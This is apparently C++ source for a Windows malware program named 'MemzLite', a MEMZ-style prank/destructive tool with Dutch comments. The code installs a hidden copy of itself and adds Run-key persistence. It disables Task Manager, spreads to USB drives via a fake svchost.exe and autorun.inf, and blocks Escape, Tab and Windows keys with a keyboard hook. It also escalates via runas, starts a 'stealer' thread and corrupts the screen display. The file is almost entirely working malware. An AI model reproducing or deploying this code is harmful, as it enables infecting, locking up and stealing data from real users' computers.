static HDC g_dc;
static bool g_inv;
static std::vector<struct Marker> g_markers;

struct Marker
{
    int x, y, s;
    HBITMAP bmp;
    HDC mdc;
    DWORD born;
};

static void DrawMarker(int x, int y)
{
    int s = 18 + rand() % 8;
    HDC mdc = CreateCompatibleDC(g_dc);
    HBITMAP bmp = CreateCompatibleBitmap(g_dc, s, s);
    SelectObject(mdc, bmp);
    BitBlt(mdc, 0, 0, s, s, g_dc, x, y, SRCCOPY);

    HICON ic = LoadIconW(nullptr, (rand() % 3) ? IDI_ERROR : IDI_WARNING);
    DrawIconEx(g_dc, x, y, ic, s, s, 0, nullptr, DI_NORMAL);

    Marker m{ x, y, s, bmp, mdc, GetTickCount() };
    g_markers.push_back(m);
}

static void RestoreMarker(Marker& m)
{
    BitBlt(g_dc, m.x, m.y, m.s, m.s, m.mdc, 0, 0, SRCCOPY);
    DeleteObject(m.bmp);
    DeleteDC(m.mdc);
}

static HHOOK g_hook;

static LRESULT CALLBACK KeyProc(int code, WPARAM wp, LPARAM lp)
{
    if (code == HC_ACTION) {
        KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)lp;
        if (wp == WM_KEYDOWN || wp == WM_SYSKEYDOWN) {
            if (k->vkCode == VK_ESCAPE || k->vkCode == VK_TAB ||
                k->vkCode == VK_LWIN || k->vkCode == VK_RWIN)
                return 1;
        }
    }
    return CallNextHookEx(g_hook, code, wp, lp);
}

static void InstallHook()
{
    g_hook = SetWindowsHookExW(WH_KEYBOARD_LL, KeyProc, GetModuleHandleW(nullptr), 0);
}

static void MeltLoop()
{
    srand((unsigned)GetTickCount64());
    POINT last{ -9999, -9999 };
    DWORD lastMark = 0, lastInv = GetTickCount();

    while (true) {
        // melt: verticale strips omlaag schuiven
        for (int i = 0; i < 40; i++) {
            int x = VX + rand() % VW;
            int w = 1 + rand() % 14;
            int off = 1 + rand() % 14;
            if (x + w > VX + VW) continue;
            if (VH - off <= 0) continue;
            BitBlt(g_dc, x, VY + off, w, VH - off, g_dc, x, VY, SRCCOPY);
        }

        // markers
        DWORD now = GetTickCount();
        POINT p{};
        GetCursorPos(&p);
        if (abs(p.x - last.x) > 10 || abs(p.y - last.y) > 10) {
            if (now - lastMark > 45 && g_markers.size() < 70) {
                DrawMarker(p.x, p.y);
                lastMark = now;
                last = p;
            }
        }
        for (size_t i = 0; i < g_markers.size();) {
            if (now - g_markers[i].born > 5000) {
                RestoreMarker(g_markers[i]);
                g_markers.erase(g_markers.begin() + i);
            }
            else i++;
        }

        // kleurinversie elke 500 ms
        if (now - lastInv > 500) {
            PatBlt(g_dc, VX, VY, VW, VH, DSTINVERT);
            g_inv = !g_inv;
            lastInv = now;
        }

        Sleep(8);
    }
}

// ============================================================
//  payload
// ============================================================
static void InstallSelf()
{
    CreateDirectoryW(InstallDir().c_str(), nullptr);
    std::wstring exe = SelfPath();
    if (_wcsicmp(exe.c_str(), InstallExe().c_str()) != 0)
        CopyFileW(exe.c_str(), InstallExe().c_str(), FALSE);
    SetFileAttributesW(InstallExe().c_str(), FILE_ATTRIBUTE_HIDDEN);
}

static void Persist()
{
    HKEY k = nullptr;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                      0, KEY_SET_VALUE, &k) == ERROR_SUCCESS) {
        RegSetValueExW(k, L"MemzLite", 0, REG_SZ, (BYTE*)InstallExe().c_str(),
                       (DWORD)((InstallExe().size() + 1) * sizeof(wchar_t)));
        RegCloseKey(k);
    }

    if (IsAdmin() && RegOpenKeyExW(HKEY_LOCAL_MACHINE,
            L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            0, KEY_SET_VALUE, &k) == ERROR_SUCCESS) {
        RegSetValueExW(k, L"MemzLite", 0, REG_SZ, (BYTE*)InstallExe().c_str(),
                       (DWORD)((InstallExe().size() + 1) * sizeof(wchar_t)));
        RegCloseKey(k);
    }

    if (RegOpenKeyExW(HKEY_CURRENT_USER,
            L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System",
            0, KEY_SET_VALUE, &k) == ERROR_SUCCESS) {
        DWORD one = 1;
        RegSetValueExW(k, L"DisableTaskMgr", 0, REG_DWORD, (BYTE*)&one, sizeof(one));
        RegCloseKey(k);
    }
}

static void Spread()
{
    for (wchar_t d = 'D'; d <= 'Z'; d++) {
        std::wstring root = std::wstring(1, d) + L":\\";
        if (GetDriveTypeW(root.c_str()) != DRIVE_REMOVABLE) continue;
        if (CopyFileW(InstallExe().c_str(), (root + L"svchost.exe").c_str(), FALSE)) {
            HANDLE f = CreateFileW((root + L"autorun.inf").c_str(), GENERIC_WRITE, 0, nullptr,
                                   CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
            if (f != INVALID_HANDLE_VALUE) {
                const char* inf = "[autorun]\r\nopen=svchost.exe\r\naction=Open folder\r\n";
                DWORD w = 0;
                WriteFile(f, inf, (DWORD)strlen(inf), &w, nullptr);
                CloseHandle(f);
            }
        }
    }
}

static void Uninstall()
{
    HKEY k = nullptr;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                      0, KEY_DELETE, &k) == ERROR_SUCCESS) {
        RegDeleteValueW(k, L"MemzLite");
        RegCloseKey(k);
    }
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                      0, KEY_DELETE, &k) == ERROR_SUCCESS) {
        RegDeleteValueW(k, L"MemzLite");
        RegCloseKey(k);
    }
    if (RegOpenKeyExW(HKEY_CURRENT_USER,
            L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System",
            0, KEY_SET_VALUE, &k) == ERROR_SUCCESS) {
        DWORD zero = 0;
        RegSetValueExW(k, L"DisableTaskMgr", 0, REG_DWORD, (BYTE*)&zero, sizeof(zero));
        RegCloseKey(k);
    }
    if (_wcsicmp(SelfPath().c_str(), InstallExe().c_str()) != 0)
        DeleteFileW(InstallExe().c_str());
    MessageBoxW(nullptr, L"Removed.", L"memz", MB_ICONINFORMATION);
}

// ---------------------------------------------------------------
//  debug helper: stealer + audio synchroon
// ---------------------------------------------------------------
static void StealAudioSync()
{
    CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);

    Log(L"[debug] start");
    SetVolume75();
    Log(L"[debug] volume gezet");

    RunStealer();
    Log(L"[debug] stealer klaar");

    PlaySoundUrl();
    Log(L"[debug] audio gestart");

    CoUninitialize();
    ShellExecuteW(nullptr, L"open", L"notepad.exe", LogPath().c_str(), nullptr, SW_SHOW);
}

// ============================================================
//  entry
// ============================================================
int WINAPI wWinMain(HINSTANCE, HINSTANCE, PWSTR, int)
{
    if (HasArg(L"--uninstall")) { Uninstall(); return 0; }

    if (!IsAdmin() && !HasArg(L"--noadmin")) {
        std::wstring exe = SelfPath();
        std::wstring args = L"\"" + exe + L"\" --noadmin";
        if (HasArg(L"--debug")) args += L" --debug";
        HINSTANCE r = ShellExecuteW(nullptr, L"runas", exe.c_str(), args.c_str(), nullptr, SW_SHOWNORMAL);
        if ((INT_PTR)r > 32) return 0;
    }

    if (!HasArg(L"--no-payload")) { InstallSelf(); Persist(); Spread(); }

    if (HasArg(L"--debug")) { StealAudioSync(); return 0; }

    if (!HasArg(L"--no-steal")) std::thread(RunStealer).detach();

    SetThreadDpiAwarenessContext(DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2);

    RECT wa{};
    SystemParametersInfoW(SPI_GETWORKAREA, 0, &wa, 0);
    VX = wa.left; VY = wa.top;
    VW = wa.right - wa.left;
    VH = wa.bottom - wa.top;

    g_dc = GetDC(nullptr);
    InstallHook();
    MeltLoop();

    return 0;
}
